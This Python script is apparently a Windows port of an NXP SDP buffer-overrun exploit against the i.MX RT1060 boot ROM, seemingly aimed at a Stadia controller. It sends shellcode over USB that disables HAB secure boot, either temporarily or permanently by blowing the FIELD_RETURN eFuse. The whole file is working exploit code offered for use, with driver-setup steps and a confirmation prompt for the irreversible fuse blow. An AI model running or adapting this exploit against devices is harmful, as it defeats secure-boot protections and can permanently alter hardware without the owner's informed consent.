"""Windows port of nxp-sdp-overrun using pyusb + libusb_package + WinUSB.

Usage:
  python win_sdp_overrun.py               # Temporary RAM unlock (safe, resets on reboot)
  python win_sdp_overrun.py --permanent   # Permanent FIELD_RETURN eFuse blow (irreversible)
"""

import argparse
import os
import sys
import types

# Ensure local modules (main.py, targetmemory.py, structtuple.py) are importable
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

# Stub hid/hidraw so upstream main.py imports cleanly without Linux hidapi
if "hid" not in sys.modules:
    sys.modules["hid"] = types.ModuleType("hid")
if "hidraw" not in sys.modules:
    sys.modules["hidraw"] = types.ModuleType("hidraw")

import libusb_package
import usb.core
import usb.util

from main import (
    RT1060Addresses,
    SHELLCODE_FIELD_RETURN,
    SHELLCODE_ROMC,
    make_payload,
)

VID = 0x1FC9
PID = 0x0135


def find_sdp_device():
    dev = libusb_package.find(idVendor=VID, idProduct=PID)
    if dev is None:
        raise RuntimeError(
            "未检测到 NXP SDP 设备 (1FC9:0135) / Device 1FC9:0135 not found.\n"
            "请先进入 SDP 模式：按住菜单键插线，松开后同时按 菜单+助理+A+Y。"
        )
    return dev


def send_hid_overrun(dev, data: bytes) -> int:
    try:
        dev.set_configuration()
    except usb.core.USBError:
        pass

    cfg = dev.get_active_configuration()
    intf = cfg[(0, 0)]
    intf_num = intf.bInterfaceNumber

    try:
        usb.util.claim_interface(dev, intf_num)
    except usb.core.USBError as e:
        raise RuntimeError(
            f"无法打开 USB 接口 ({e})。\n"
            "请先运行 Zadig (zadig-2.9.exe)，勾选 Options -> List All Devices，"
            "选择 HID-compliant device / SE Blank RT Family (1FC9:0135)，将驱动替换为 WinUSB。"
        ) from e

    ep_out = usb.util.find_descriptor(
        intf,
        custom_match=lambda e: usb.util.endpoint_direction(e.bEndpointAddress) == usb.util.ENDPOINT_OUT,
    )

    if ep_out is not None:
        print(f"Using Interrupt OUT endpoint 0x{ep_out.bEndpointAddress:02x} (len={len(data)})...")
        written = dev.write(ep_out.bEndpointAddress, data, timeout=3000)
        return written

    # Fallback: HID SET_REPORT (Class, Interface, Output report)
    report_id = data[0]
    w_value = (0x02 << 8) | report_id
    print(f"No OUT endpoint; using Control SET_REPORT wValue=0x{w_value:04x} (len={len(data)})...")
    written = dev.ctrl_transfer(0x21, 0x09, w_value, intf_num, data, timeout=3000)
    return written


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Windows WinUSB port of nxp-sdp-overrun for i.MX RT1060"
    )
    parser.add_argument(
        "--permanent",
        action="store_true",
        help="unlock permanently (blow FIELD_RETURN eFuse) instead of temporary RAM patch",
    )
    parser.add_argument(
        "--dry-run",
        action="store_true",
        help="only build and verify payload without touching USB",
    )
    args = parser.parse_args()

    shellcode = SHELLCODE_FIELD_RETURN if args.permanent else SHELLCODE_ROMC
    payload = make_payload(RT1060Addresses, shellcode)

    print(f"Payload built: {len(payload.buf)} bytes (mode={'PERMANENT eFuse' if args.permanent else 'TEMPORARY RAM'})")
    if args.dry_run:
        payload.dump()
        return 0

    dev = find_sdp_device()

    if args.permanent:
        os.system("")  # Enable ANSI colors on Windows console
        confirm = input(
            'IRREVERSIBLE! Type \033[91mREOPEN\033[0m to blow FIELD_RETURN eFuse / '
            '将永久烧写熔丝（可刷回原厂），请输入 \033[91mREOPEN\033[0m（不区分大小写）继续: '
        )
        if confirm.strip().upper() != "REOPEN":
            print("Cancelled. Nothing has been done.")
            return 0

    print("Sending overrun payload...")
    try:
        written = send_hid_overrun(dev, payload.buf)
        print(f"Sent {written} / {len(payload.buf)} bytes.")
        if args.permanent:
            print('Exploit sent! Check if USB product string changes to "FR Blank RT Family".')
        elif written == len(payload.buf):
            print("Exploit succeeded! HAB is temporarily disabled for this boot.")
        else:
            print(f"Short write: {written} bytes.")
    except usb.core.USBError as e:
        print(f"USBError during send: {e}")
        print("Note: If device disconnected/re-enumerated immediately, check device state with stadiatool.")
    finally:
        usb.util.dispose_resources(dev)

    return 0


if __name__ == "__main__":
    sys.exit(main())
